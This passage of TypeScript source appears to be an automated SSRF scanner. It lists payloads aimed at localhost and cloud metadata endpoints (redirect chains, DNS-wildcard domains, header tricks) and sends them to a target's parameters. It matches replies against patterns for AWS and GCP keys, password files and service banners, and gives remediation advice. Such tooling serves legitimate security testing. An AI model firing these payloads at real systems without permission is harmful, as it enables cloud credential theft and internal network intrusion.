    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-proto-008',
    payload: 'ftp://127.0.0.1:21/',
    category: 'protocol-smuggling',
    subcategory: 'ftp-protocol',
    targetHost: '127.0.0.1',
    targetPort: 21,
    description: 'FTP protocol - anonymous login attempt',
    severity: 'medium',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'FTP service enumeration',
    isBlind: false,
    contentIndicators: [/220/i, /FTP/i, /vsftpd/i, /FileZilla/i, /ready/i]
  },

  // ==========================================================================
  // REDIRECT-BASED SSRF
  // ==========================================================================
  {
    id: 'ssrf-redir-001',
    payload: 'https://example.com/redirect?url=http://127.0.0.1',
    category: 'redirect',
    subcategory: 'open-redirect-chain',
    targetHost: '127.0.0.1',
    description: 'Open redirect chain to localhost',
    severity: 'high',
    bypassTechnique: 'redirect-chain',
    expectedBehavior: 'Server follows redirect to internal',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-redir-002',
    payload: 'https://example.com/redirect?url=http://169.254.169.254/latest/meta-data/',
    category: 'redirect',
    subcategory: 'open-redirect-aws',
    targetHost: '169.254.169.254',
    description: 'Open redirect chain to AWS metadata',
    severity: 'critical',
    bypassTechnique: 'redirect-chain',
    expectedBehavior: 'Cloud metadata via redirect',
    isBlind: false,
    contentIndicators: [/ami-/i, /instance-id/i, /iam/i]
  },
  {
    id: 'ssrf-redir-003',
    payload: 'https://tinyurl.com/ytest',  // Example placeholder
    category: 'redirect',
    subcategory: 'url-shortener',
    targetHost: '',
    description: 'URL shortener redirect (test if followed)',
    severity: 'medium',
    bypassTechnique: 'url-shortener',
    expectedBehavior: 'Shortener redirects to internal',
    isBlind: false
  },
  {
    id: 'ssrf-redir-004',
    payload: 'https://bit.ly/test123',  // Example placeholder
    category: 'redirect',
    subcategory: 'url-shortener-bitly',
    targetHost: '',
    description: 'Bit.ly shortener redirect',
    severity: 'medium',
    bypassTechnique: 'url-shortener',
    expectedBehavior: 'Bit.ly redirect following',
    isBlind: false
  },

  // ==========================================================================
  // DNS REBINDING INDICATORS
  // ==========================================================================
  {
    id: 'ssrf-dns-001',
    payload: 'http://127.0.0.1.nip.io',
    category: 'dns-rebinding',
    subcategory: 'nip-io',
    targetHost: '127.0.0.1',
    description: 'nip.io wildcard DNS to 127.0.0.1',
    severity: 'high',
    bypassTechnique: 'dns-wildcard',
    expectedBehavior: 'Wildcard DNS resolves to internal',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-dns-002',
    payload: 'http://localhost.sslip.io',
    category: 'dns-rebinding',
    subcategory: 'sslip-io',
    targetHost: '127.0.0.1',
    description: 'sslip.io resolves to IP in name',
    severity: 'high',
    bypassTechnique: 'dns-wildcard',
    expectedBehavior: 'IP-as-subdomain bypass',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-dns-003',
    payload: 'http://169254169254.readthedocs.io',
    category: 'dns-rebinding',
    subcategory: 'readthedocs',
    targetHost: '169.254.169.254',
    description: 'readthedocs.io IP subdomain',
    severity: 'high',
    bypassTechnique: 'dns-wildcard',
    expectedBehavior: 'Cloud metadata IP via subdomain',
    isBlind: false,
    contentIndicators: [/169\.254\.169\.254/i, /meta-data/i]
  },
  {
    id: 'ssrf-dns-004',
    payload: 'http://localdev.me',
    category: 'dns-rebinding',
    subcategory: 'localdev-me',
    targetHost: '127.0.0.1',
    description: 'localdev.me always resolves to 127.0.0.1',
    severity: 'high',
    bypassTechnique: 'dns-reserved',
    expectedBehavior: 'Reserved TLD for development',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-dns-005',
    payload: 'http://vcap.me',
    category: 'dns-rebinding',
    subcategory: 'vcap-me',
    targetHost: '127.0.0.1',
    description: 'vcap.me resolves to 127.0.0.1',
    severity: 'high',
    bypassTechnique: 'dns-reserved',
    expectedBehavior: 'Cloud Foundry test domain',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },

  // ==========================================================================
  // HEADER-BASED SSRF (X-Forwarded-For, etc.)
  // ==========================================================================
  {
    id: 'ssrf-header-001',
    payload: 'http://127.0.0.1',
    category: 'header-based',
    subcategory: 'url-header',
    targetHost: '127.0.0.1',
    description: 'URL parameter with header manipulation',
    severity: 'high',
    bypassTechnique: 'header-manipulation',
    expectedBehavior: 'Backend trusts forwarded header',
    isBlind: false
  }
];

// ============================================================================
// SSRF Scanner Class - Production Implementation
// ============================================================================

class SSRFScanner {
  private timeout: number = 15000;
  private delayThreshold: number = 5000;

  constructor() {
    console.log(`[SSRF Scanner] Initialized with ${SSRF_PAYLOADS.length} payloads`);
  }

  /**
   * Establish baseline response from target
   * Critical for timing-based detection
   */
  private async establishBaseline(
    targetUrl: string,
    method: string = 'GET',
    customHeaders?: Record<string, string>
  ): Promise<BaselineResult> {
    const startTime = Date.now();
    
    try {
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), this.timeout);
      
      const headers: Record<string, string> = {
        'Accept': '*/*',
        'User-Agent': 'SecurityAudit/1.0 SSRF-Baseline',
        ...customHeaders
      };

      const response = await fetch(targetUrl, {
        method,
        headers,
        signal: controller.signal,
        redirect: 'follow'
      });

      const body = await response.text();
      const responseTime = Date.now() - startTime;
      clearTimeout(timeoutId);

      return {
        statusCode: response.status,
        responseTimeMs: responseTime,
        bodyLength: body.length,
        bodyHash: this.simpleHash(body),
        headers: Object.fromEntries(response.headers.entries())
      };
    } catch (error) {
      return {
        statusCode: 0,
        responseTimeMs: Date.now() - startTime,
        bodyLength: 0,
        bodyHash: 'error',
        headers: {}
      };
    }
  }

  /**
   * Simple hash function for body comparison
   */
  private simpleHash(str: string): string {
    let hash = 0;
    for (let i = 0; i < Math.min(str.length, 1000); i++) {
      const char = str.charCodeAt(i);
      hash = ((hash << 5) - hash) + char;
      hash = hash & hash;
    }
    return hash.toString(16);
  }

  /**
   * Execute single SSRF test with real HTTP request
   */
  private async executeSSRFTest(
    targetUrl: string,
    paramName: string,
    paramValue: string,
    payload: SsrfTestPayload,
    method: string = 'GET',
    customHeaders?: Record<string, string>,
    baseline?: BaselineResult
  ): Promise<SSRFTestResult> {
    const testStartTime = Date.now();
    
    try {
      // Construct test URL with payload injected
      const url = new URL(targetUrl);
      
      // For header-based tests, we modify headers instead of params
      if (payload.category === 'header-based') {
        // Will be handled separately
      } else {
        // Inject payload into parameter
        url.searchParams.set(paramName, payload.payload);
      }

      const testUrl = url.toString();
      const controller = new AbortController();
      
      // Set timeout based on whether this is a blind test
      const testTimeout = payload.isBlind 
        ? (payload.expectedDelayMs || 5000) + 5000 
        : this.timeout;
      
      const timeoutId = setTimeout(() => controller.abort(), testTimeout);

      const headers: Record<string, string> = {
        'Accept': '*/*',
        'User-Agent': 'SecurityAudit/1.0 SSRF-Test',
        ...customHeaders
      };

      // Add SSRF-related headers for header-based tests
      if (payload.category === 'header-based') {
        headers['X-Forwarded-Host'] = '127.0.0.1';
        headers['X-Forwarded-For'] = '127.0.0.1';
        headers['X-Original-URL'] = payload.payload;
        headers['X-Rewrite-URL'] = payload.payload;
      }

      const response = await fetch(testUrl, {
        method,
        headers,
        signal: controller.signal,
        redirect: 'manual' // Don't auto-follow redirects - we want to see them
      });

      const body = await response.text();
      const responseTime = Date.now() - testStartTime;
      clearTimeout(timeoutId);

      // Get redirect location if present
      const redirectUrl = response.headers.get('location') || undefined;

      const result: SSRFTestResult = {
        payloadId: payload.id,
        payload: payload.payload,
        url: testUrl,
        statusCode: response.status,
        responseTimeMs: responseTime,
        bodyLength: body.length,
        bodySnippet: body.substring(0, 1000),
        headers: Object.fromEntries(response.headers.entries()),
        redirectUrl,
        isVulnerable: false,
        confidence: 0,
        evidence: '',
        detectionMethod: 'content'
      };

      // Run detection analysis
      const detection = this.analyzeSSRFResponse(result, payload, baseline);
      
      return {
        ...result,
        ...detection
      };

    } catch (error) {
      const responseTime = Date.now() - testStartTime;
      const errorMessage = error instanceof Error ? error.message : 'Unknown error';
      
      // Error itself can be an indicator (connection refused = port exists but closed)
      const result: SSRFTestResult = {
        payloadId: payload.id,
        payload: payload.payload,
        url: targetUrl,
        statusCode: 0,
        responseTimeMs: responseTime,
        bodyLength: 0,
        bodySnippet: '',
        headers: {},
        error: errorMessage,
        isVulnerable: false,
        confidence: 0,
        evidence: '',
        detectionMethod: 'error-message'
      };

      // Analyze error for vulnerability indicators
      const errorDetection = this.analyzeErrorForSSRF(error, payload, responseTime, baseline);
      
      return {
        ...result,
        ...errorDetection
      };
    }
  }

  /**
   * Analyze response for SSRF vulnerability indicators
   */
  private analyzeSSRFResponse(
    result: SSRFTestResult,
    payload: SsrfTestPayload,
    baseline?: BaselineResult
  ): { isVulnerable: boolean; confidence: number; evidence: string; detectionMethod: SSRFTestResult['detectionMethod'] } {
    
    const body = result.bodySnippet;
    
    // ========================================================================
    // 1. CLOUD METADATA DETECTION (Highest Priority)
    // ========================================================================
    if (payload.category === 'cloud-metadata') {
      const cloudDetection = this.detectCloudMetadata(body, payload);
      if (cloudDetection.detected) {
        return {
          isVulnerable: true,
          confidence: cloudDetection.confidence,
          evidence: cloudDetection.evidence,
          detectionMethod: 'content'
        };
      }
    }

    // ========================================================================
    // 2. FILE CONTENT DETECTION (Protocol Smuggling)
    // ========================================================================
    if (payload.category === 'protocol-smuggling' && payload.subcategory.includes('file')) {
      const fileDetection = this.detectFileContent(body);
      if (fileDetection.detected) {
        return {
          isVulnerable: true,
          confidence: fileDetection.confidence,
          evidence: fileDetection.evidence,
          detectionMethod: 'content'
        };
      }
    }

    // ========================================================================
    // 3. SERVICE FINGERPRINT DETECTION
    // ========================================================================
    if (payload.category === 'internal-services') {
      const serviceDetection = this.detectServiceFingerprint(body, payload.targetPort);
      if (serviceDetection.detected) {
        return {
          isVulnerable: true,
          confidence: serviceDetection.confidence,
          evidence: serviceDetection.evidence,
          detectionMethod: 'content'
        };
      }
    }

    // ========================================================================
    // 4. REDIRECT DETECTION
    // ========================================================================
    if ([301, 302, 303, 307, 308].includes(result.statusCode)) {
      const redirectDetection = this.detectMaliciousRedirect(result.redirectUrl || '');
      if (redirectDetection.detected) {
        return {
          isVulnerable: true,
          confidence: redirectDetection.confidence,
          evidence: redirectDetection.evidence,
          detectionMethod: 'redirect'
        };
      }
    }

    // ========================================================================
    // 5. TIMING-BASED BLIND DETECTION
    // ========================================================================
    if (payload.isBlind && baseline) {
      const timeDiff = result.responseTimeMs - baseline.responseTimeMs;
      const expectedDelay = payload.expectedDelayMs || 5000;
      
      // If response took significantly longer than baseline
      if (timeDiff > expectedDelay * 0.5) {
        return {
          isVulnerable: true,
          confidence: Math.min(0.85, (timeDiff / expectedDelay) * 0.7),
          evidence: `Timing anomaly: ${result.responseTimeMs}ms vs ${baseline.responseTimeMs}ms baseline (+${timeDiff}ms)`,
          detectionMethod: 'timing'
        };
      }
      
      // Fast response might indicate successful internal connection
      if (result.responseTimeMs < 200 && result.statusCode !== 404 && result.statusCode !== 503) {
        return {
          isVulnerable: true,
          confidence: 0.55,
          evidence: `Fast response (${result.responseTimeMs}ms) suggests local/internal connection`,
          detectionMethod: 'timing'
        };
      }
    }

    // Also check timing without baseline for obvious delays
    if (payload.isBlind && !baseline && result.responseTimeMs > (payload.expectedDelayMs || 5000) * 0.7) {
      return {
        isVulnerable: true,
        confidence: 0.65,
        evidence: `Slow response (${result.responseTimeMs}ms) indicates possible internal connection attempt`,
        detectionMethod: 'timing'
      };
    }

    // ========================================================================
    // 6. CONTENT INDICATOR MATCHING
    // ========================================================================
    if (payload.contentIndicators && payload.contentIndicators.length > 0) {
      for (const pattern of payload.contentIndicators) {
        if (pattern.test(body)) {
          const match = body.match(pattern)?.[0]?.substring(0, 100) || '';
          return {
            isVulnerable: true,
            confidence: 0.88,
            evidence: `Content pattern matched: ${match}`,
            detectionMethod: 'content'
          };
        }
      }
    }

    // ========================================================================
    // 7. STATUS CODE ANALYSIS
    // ========================================================================
    if (result.statusCode === 200 && body.length > 100) {
      // Successful response to sensitive target
      const hasContent = body.toLowerCase().includes('error') === false;
      const hasInternalContent = this.hasInternalContent(body);
      
      if (hasContent && hasInternalContent) {
        return {
          isVulnerable: true,
          confidence: 0.72,
          evidence: `Successful 200 OK with ${body.length} bytes containing internal indicators`,
          detectionMethod: 'status'
        };
      }
      
      if (hasContent && payload.severity === 'critical') {
        return {
          isVulnerable: true,
          confidence: 0.58,
          evidence: `Successful response (${body.length} bytes) to critical target`,
          detectionMethod: 'status'
        };
      }
    }

    // Connection refused (port exists but service not listening) can indicate internal reachability
    if (result.bodySnippet.includes('Connection refused') || 
        result.bodySnippet.includes('ECONNREFUSED')) {
      return {
        isVulnerable: true,
        confidence: 0.62,
        evidence: 'Connection refused indicates internal network reachability',
        detectionMethod: 'error-message'
      };
    }

    return { isVulnerable: false, confidence: 0, evidence: '', detectionMethod: 'content' };
  }

  /**
   * Detect cloud metadata in response body
   */
  private detectCloudMetadata(
    body: string,
    payload: SsrfTestPayload
  ): { detected: boolean; confidence: number; evidence: string } {
    
    // AWS Metadata Patterns
    const awsPatterns = [
      { pattern: /ami-[a-f0-9]+/i, desc: 'AMI ID' },
      { pattern: /i-[a-f0-9]{8,}/i, desc: 'Instance ID' },
      { pattern: /AIDAPFN[A-Z0-9]*/i, desc: 'AWS Profile' },
      { pattern: /ASIA[A-Z0-9]{16}/i, desc: 'AWS Access Key' },
      { pattern: /"availabilityZone"\s*:\s*"[^"]+"/i, desc: 'Availability Zone' },
      { pattern: /"instanceId"\s*:\s*"[^"]+"/i, desc: 'Instance ID field' },
      { pattern: /"privateIp"\s*:\s*"[^"]+"/i, desc: 'Private IP field' },
      { pattern: /"region"\s*:\s*"[^"]+"/i, desc: 'Region field' },
      { pattern: /"code"\s*:\s*"Success"/i, desc: 'Success code' },
      { pattern: /"lastUpdated"\s*:\s*"[^"]+"/i, desc: 'Last updated' },
      { pattern: /"type"\s*:\s*"AWS-HMAC"/i, desc: 'HMAC type' },
      { pattern: /"accessKeyId"\s*:\s*"ASI[A-Z0-9]+"/i, desc: 'Access Key ID' },
      { pattern: /"secretAccessKey"\s*:\s*"[^"]{20,}"/i, desc: 'Secret Access Key' },
      { pattern: /"token"\s*:\s*"FQo[^"]+/i, desc: 'Session Token' },
    ];

    for (const ap of awsPatterns) {
      if (ap.pattern.test(body)) {
        return {
          detected: true,
          confidence: 0.97,
          evidence: `AWS Metadata: ${ap.desc} detected - ${body.match(ap.pattern)?.[0]?.substring(0, 60)}`
        };
      }
    }

    // GCP Metadata Patterns
    const gcpPatterns = [
      { pattern: /projects\/\d+(?:-[\w]+)?/i, desc: 'Project ID/Number' },
      { pattern: /"scopes"\s*:\s*\[[^\]]+\]/i, desc: 'OAuth Scopes' },
      { pattern: /"email"\s*:\s*"[^"]*@[^"]+\.gserviceaccount\.com"/i, desc: 'Service Account Email' },
      { pattern: /ya29\.[a-zA-Z0-9_-]+/i, desc: 'OAuth2 Token' },
      { pattern: /"access_token"\s*:\s*"ya29/i, desc: 'Access Token Field' },
      { pattern: /"expires_in"\s*:\s*\d+/i, desc: 'Token Expiry' },
      { pattern: /"token_type"\s*:\s*"Bearer"/i, desc: 'Token Type' },
    ];

    for (const gp of gcpPatterns) {
      if (gp.pattern.test(body)) {
        return {
          detected: true,
          confidence: 0.95,
          evidence: `GCP Metadata: ${gp.desc} detected`
        };
      }
    }

    // Azure Metadata Patterns
    const azurePatterns = [
      { pattern: /"name"\s*:\s*"[^"]+",\s*\n\s*"location"\s*:\s*"[^"]+"/im, desc: 'VM Name & Location' },
      { pattern: /"subscriptionId"\s*:\s*"[^"]{20,}"/i, desc: 'Subscription ID' },
      { pattern: /"resourceGroupName"\s*:\s*"[^"]+"/i, desc: 'Resource Group' },
      { pattern: /"vmId"\s*:\s*"[a-f0-9-]{36}"/i, desc: 'VM UUID' },
      { pattern: /"access_token"\s*:\s*"eyJ[a-zA-Z0-9_-]+/i, desc: 'JWT Token' },
      { pattern: /"expires_on"\s*:\s*"\d+"/i, desc: 'Token Expiry' },
    ];

    for (const azp of azurePatterns) {
      if (azp.pattern.test(body)) {
        return {
          detected: true,
          confidence: 0.95,
          evidence: `Azure Metadata: ${azp.desc} detected`
        };
      }
    }

    // Generic cloud indicators
    if (body.includes('meta-data') || body.includes('metadata')) {
      if (body.length > 50 && body.includes('iam') || body.includes('security-credentials')) {
        return {
          detected: true,
          confidence: 0.85,
          evidence: 'Cloud metadata structure detected (IAM/credentials reference)'
        };
      }
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Detect file content in response (for file:// protocol)
   */
  private detectFileContent(body: string): { detected: boolean; confidence: number; evidence: string } {
    
    // Unix/Linux file patterns
    const unixFilePatterns = [
      { pattern: /^root:.*:0:0:.*:\/root:\/bin\/bash/m, desc: '/etc/passwd root entry' },
      { pattern: /^[\w-]+:x:\d+:\d+:.*$/m, desc: 'passwd format line' },
      { pattern: /\/bin\/bash|\/bin\/sh|\/usr\/sbin\/nologin|\/bin\/false/, desc: 'Shell paths' },
      { pattern: /^127\.0\.0\.1\s+localhost/m, desc: '/etc/hosts localhost' },
      { pattern: /^::1\s+localhost/m, desc: '/etc/hosts IPv6' },
      { pattern: /^nameserver\s+\d+\.\d+\.\d+\.\d+/m, desc: 'resolv.conf nameserver' },
      { pattern: /^PATH=/m, desc: 'Environment variable' },
      { pattern: /^HOME=/m, desc: 'HOME variable' },
      { pattern: /^[A-Z_]+=[\/\w.:]+/m, desc: 'Env var format' },
    ];

    for (const fp of unixFilePatterns) {
      if (fp.pattern.test(body)) {
        return {
          detected: true,
          confidence: 0.95,
          evidence: `File content: ${fp.desc}`
        };
      }
    }

    // Windows file patterns
    const windowsFilePatterns = [
      { pattern: /\[fonts\]/i, desc: 'win.ini fonts section' },
      { pattern: /\[extensions\]/i, desc: 'system.ini extensions' },
      { pattern: /for 16-bit app support/i, desc: 'system.ini legacy text' },
      { pattern: /BOOT\.INI/i, desc: 'boot.ini reference' },
    ];

    for (const wp of windowsFilePatterns) {
      if (wp.pattern.test(body)) {
        return {
          detected: true,
          confidence: 0.92,
          evidence: `File content: ${wp.desc}`
        };
      }
    }

    // Shadow file patterns (higher privilege)
    if (/^root:[!$6]$/.test(body) || /^\$[156]\$/.test(body)) {
      return {
        detected: true,
        confidence: 0.98,
        evidence: 'Password hash format detected (shadow file)'
      };
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Detect service fingerprints in response
   */
  private detectServiceFingerprint(
    body: string,
    port?: number
  ): { detected: boolean; confidence: number; evidence: string } {
    
    // Redis
    if (body.includes('redis_version') || body.includes('# Server') || body.includes('# Clients')) {
      return {
        detected: true,
        confidence: 0.97,
        evidence: `Redis server response: ${body.substring(0, 100)}`
      };
    }

    // MySQL
    if (body.includes('mysql') || (/\d\.\d+\.\d+/.test(body) && body.includes('host'))) {
      return {
        detected: true,
        confidence: 0.92,
        evidence: `MySQL-like response detected`
      };
    }

    // PostgreSQL
    if (body.includes('postgresql') || body.includes('3.0') || body.includes('authentication')) {
      return {
        detected: true,
        confidence: 0.90,
        evidence: `PostgreSQL-like response detected`
      };
    }

    // Elasticsearch
    if (body.includes('cluster_name') || body.includes('"version"') && body.includes('lucene')) {
      return {
        detected: true,
        confidence: 0.94,
        evidence: `Elasticsearch cluster response`
      };
    }

    // Prometheus
    if (body.includes('prometheus') || body.includes('alertmanager') || body.includes('tsdb')) {
      return {
        detected: true,
        confidence: 0.92,
        evidence: `Prometheus monitoring response`
      };
    }

    // Consul
    if (body.includes('consul') || (body.includes('services') && body.includes('nodes'))) {
      return {
        detected: true,
        confidence: 0.90,
        evidence: `Consul service discovery response`
      };
    }

    // etcd
    if (body.includes('etcdserver') || body.includes('cluster') && body.includes('members')) {
      return {
        detected: true,
        confidence: 0.90,
        evidence: `etcd key-value store response`
      };
    }

    // SMTP
    if (/^220/.test(body) && (body.includes('SMTP') || body.includes('ESMTP') || body.includes('Postfix') || body.includes('Sendmail'))) {
      return {
        detected: true,
        confidence: 0.88,
        evidence: `SMTP server banner: ${body.substring(0, 80)}`
      };
    }

    // FTP
    if (/^220/.test(body) && (body.includes('FTP') || body.includes('vsftpd') || body.includes('FileZilla'))) {
      return {
        detected: true,
        confidence: 0.88,
        evidence: `FTP server response: ${body.substring(0, 80)}`
      };
    }

    // Generic service response (non-HTML content that isn't an error page)
    if (body.length > 10 && !body.toLowerCase().includes('<html') && !body.toLowerCase().includes('<!doctype')) {
      if (!body.toLowerCase().includes('error') && !body.toLowerCase().includes('not found')) {
        return {
          detected: true,
          confidence: 0.65,
          evidence: `Non-HTML service response (${body.length} bytes)`
        };
      }
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Detect malicious redirect targets
   */
  private detectMaliciousRedirect(location: string): { detected: boolean; confidence: number; evidence: string } {
    if (!location) return { detected: false, confidence: 0, evidence: '' };

    const dangerousTargets = [
      /127\.0\.0\.1/,
      /localhost/i,
      /169\.254\.169\.254/,
      /10\.\d+\.\d+\.\d+/,
      /172\.(1[6-9]|2\d|3[01])\.\d+\.\d+/,
      /192\.168\.\d+\.\d+/,
      /0x7f000001/,
      /\[::1\]/,
      /metadata\.(google|azure|amazon|alibaba)\.*/i,
    ];

    for (const dt of dangerousTargets) {
      if (dt.test(location)) {
        return {
          detected: true,
          confidence: 0.90,
          evidence: `Redirect to internal/sensitive target: ${location.substring(0, 100)}`
        };
      }
    }

    return { detected: false, confidence: 0, evidence: '' };
  }

  /**
   * Check for internal content indicators
   */
  private hasInternalContent(body: string): boolean {
    const internalIndicators = [
      /localhost/i,
      /127\.0\.0\.1/i,
      /10\.\d+\.\d+\.\d+/,
      /172\.(1[6-9]|2\d|3[01])\.\d+\.\d+/,
      /192\.168\.\d+\.\d+/,
      /internal/i,
      /admin/i,
      /dashboard/i,
      /management/i,
      /private/i,
      /staging/i,
      /development/i,
    ];

    return internalIndicators.some(p => p.test(body));
  }

  /**
   * Analyze errors for SSRF indicators
   */
  private analyzeErrorForSSRF(
    error: unknown,
    payload: SsrfTestPayload,
    responseTime: number,
    baseline?: BaselineResult
  ): { isVulnerable: boolean; confidence: number; evidence: string; detectionMethod: SSRFTestResult['detectionMethod'] } {
    
    const errorMsg = error instanceof Error ? error.message : String(error);
    
    // Connection refused = we reached the host but port was closed
    if (errorMsg.includes('Connection refused') || errorMsg.includes('ECONNREFUSED')) {
      return {
        isVulnerable: true,
        confidence: 0.70,
        evidence: `Connection refused to ${payload.targetHost}:${payload.targetPort || 80} - host reachable`,
        detectionMethod: 'error-message'
      };
    }

    // Connection reset = host exists
    if (errorMsg.includes('Connection reset') || errorMsg.includes('ECONNRESET')) {
      return {
        isVulnerable: true,
        confidence: 0.68,
        evidence: `Connection reset by ${payload.targetHost} - host reachable`,
        detectionMethod: 'error-message'
      };
    }

    // Timeout on internal target could mean slow service
    if (errorMsg.includes('abort') || errorMsg.includes('timeout') || errorMsg.includes('AbortError')) {
      if (payload.isBlind && responseTime > (payload.expectedDelayMs || 5000) * 0.6) {
        return {
          isVulnerable: true,
          confidence: 0.72,
          evidence: `Timeout after ${responseTime}ms - possible slow internal service`,
          detectionMethod: 'timing'
        };
      }
    }

    // DNS resolution failure for known-good addresses is interesting
    if (errorMsg.includes('ENOTFOUND') || errorMsg.includes('DNS')) {
      // These are expected for some bypass techniques
      return {
        isVulnerable: false,
        confidence: 0,
        evidence: '',
        detectionMethod: 'error-message'
      };
    }

    return { isVulnerable: false, confidence: 0, evidence: '', detectionMethod: 'error-message' };
  }

  /**
   * Main scan execution method
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    
    try {
      console.log(`[SSRF Scanner] Starting scan: ${request.target}`);
      
      // Parse target URL
      let targetUrl: URL;
      try {
        targetUrl = new URL(request.target);
      } catch {
        throw new Error(`Invalid target URL: ${request.target}`);
      }

      // Configure options
      this.timeout = request.timeout || 15000;
      this.delayThreshold = request.delayThreshold || 5000;

      // Step 1: Establish baseline
      console.log('[SSRF Scanner] Establishing baseline response...');
      const baseline = await this.establishBaseline(
        request.target,
        request.method || 'GET',
        request.headers
      );
      console.log(`[SSRF Scanner] Baseline: ${baseline.responseTimeMs}ms, Status: ${baseline.statusCode}, Body: ${baseline.bodyLength} bytes`);

      // Step 2: Select payloads to test
      let payloadsToTest = [...SSRF_PAYLOADS];
      
      if (request.scanTypes && request.scanTypes.length > 0) {
        payloadsToTest = payloadsToTest.filter(p =>
          request.scanTypes!.some(t => p.category.includes(t) || p.subcategory.includes(t))
        );
      }

      // Prioritize critical payloads first
      payloadsToTest.sort((a, b) => {
        const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
        return (severityOrder[a.severity] || 5) - (severityOrder[b.severity] || 5);
      });

      // Limit total payloads to prevent excessive scanning
      payloadsToTest = payloadsToTest.slice(0, 100);

      console.log(`[SSRF Scanner] Testing ${payloadsToTest.length} payloads`);

      // Step 3: Extract parameters to test
      const paramsToTest = this.extractParameters(targetUrl, request.params);
      
      // If no params found, use common parameter names
      const testParams = paramsToTest.length > 0 
        ? paramsToTest 
        : [{ name: 'url', value: '' }, { name: 'target', value: '' }, { name: 'uri', value: '' }, { name: 'path', value: '' }, { name: 'dest', value: '' }, { name: 'redirect', value: '' }, { name: 'callback', value: '' }, { name: 'return_to', value: '' }, { name: 'next', value: '' }, { name: 'link', value: '' }];

      // Step 4: Execute tests
      const testResults: SSRFTestResult[] = [];
      const vulnerabilities: Vulnerability[] = [];

      for (const param of testParams.slice(0, 3)) { // Max 3 params to prevent excessive tests
        for (const payload of payloadsToTest) {
          const result = await this.executeSSRFTest(
            request.target,
            param.name,
            param.value,
            payload,
            request.method || 'GET',
            request.headers,
            baseline
          );
          
          testResults.push(result);

          if (result.isVulnerable && result.confidence >= 0.5) {
            vulnerabilities.push({
              id: `ssrf-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
              type: 'ssrf',
              subtype: `${payload.category}/${payload.subcategory}`,
              parameter: param.name,
              payload: payload.payload,
              evidence: result.evidence,
              confidence: result.confidence,
              severity: payload.severity,
              targetAccessed: payload.targetHost,
              remediation: this.getRemediation(payload.category),
              requestUrl: result.url,
              responseSnippet: result.bodySnippet?.substring(0, 500) || '',
              responseTimeMs: result.responseTimeMs,
              detectionMethod: result.detectionMethod,
              timestamp: new Date().toISOString()
            });
          }

          // Small delay to avoid overwhelming target
          await new Promise(resolve => setTimeout(resolve, 50));
        }
      }

      // Build result
      const scanResult: ScanResult = {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: testParams.length,
        testedPayloads: testResults.length,
        baselineResponseTime: baseline.responseTimeMs,
        testResults: testResults.filter(r => r.isVulnerable || r.error) // Include interesting results
      };

      console.log(`[SSRF Scanner] Scan complete: ${vulnerabilities.length} vulnerabilities found`);
      
      return scanResult;

    } catch (error) {
      console.error(`[SSRF Scanner] Scan error:`, error);
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        baselineResponseTime: 0,
        testResults: [],
        error: error instanceof Error ? error.message : 'Unknown error'
      };
    }
  }

  /**
   * Extract parameters from URL
   */
  private extractParameters(url: URL, customParams?: Record<string, string>): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value: String(value) });
      });
    }
    
    return params;
  }

  /**
   * Calculate summary statistics
   */
  private calculateSummary(vulnerabilities: Vulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length,
      info: vulnerabilities.filter(v => v.severity === 'info').length
    };
  }

  /**
   * Get remediation advice
   */
  private getRemediation(category: string): string {
    const remediations: Record<string, string> = {
      'localhost': 'Block requests to localhost/private IPs (127.0.0.1, ::1, 0.0.0.0). Use allowlists for allowed domains/IPs.',
      'loopback': 'Implement strict IP validation to reject all loopback address variations. Use proper URL parsing libraries that handle edge cases.',
      'ipv6-loopback': 'Block IPv6 loopback (::1), unspecified (::), and IPv4-mapped (::ffff:127.0.0.1) addresses at the network level.',
      'private-network': 'Block RFC 1918 private ranges (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16). Implement network-level filtering.',
      'cloud-metadata': 'Block access to link-local (169.254.0.0/16) and cloud metadata endpoints. Use IMDSv2 for AWS with hop limit of 1. Disable metadata access at network level.',
      'aws-metadata': 'Use AWS IMDSv2 (PUT token first). Set metadata hop limit to 1. Block 169.254.169.254 at security groups.',
      'gcp-metadata': 'Block metadata.google.internal. Disable metadata API access if not needed. Use VPC Service Controls.',
      'azure-metadata': 'Use Managed Identity with proper RBAC. Block 169.254.169.254 in NSG rules. Require MSI authentication.',
      'internal-services': 'Segment internal networks. Use firewall rules to restrict inter-service communication. Implement mTLS.',
      'bypass': 'Use strict URL validation with canonicalization. Normalize URLs before processing. Implement defense-in-depth with multiple validation layers.',
      'protocol-smuggling': 'Allow only http/https protocols. Block file://, gopher://, dict://, ftp:// and other schemes. Validate protocol before making requests.',
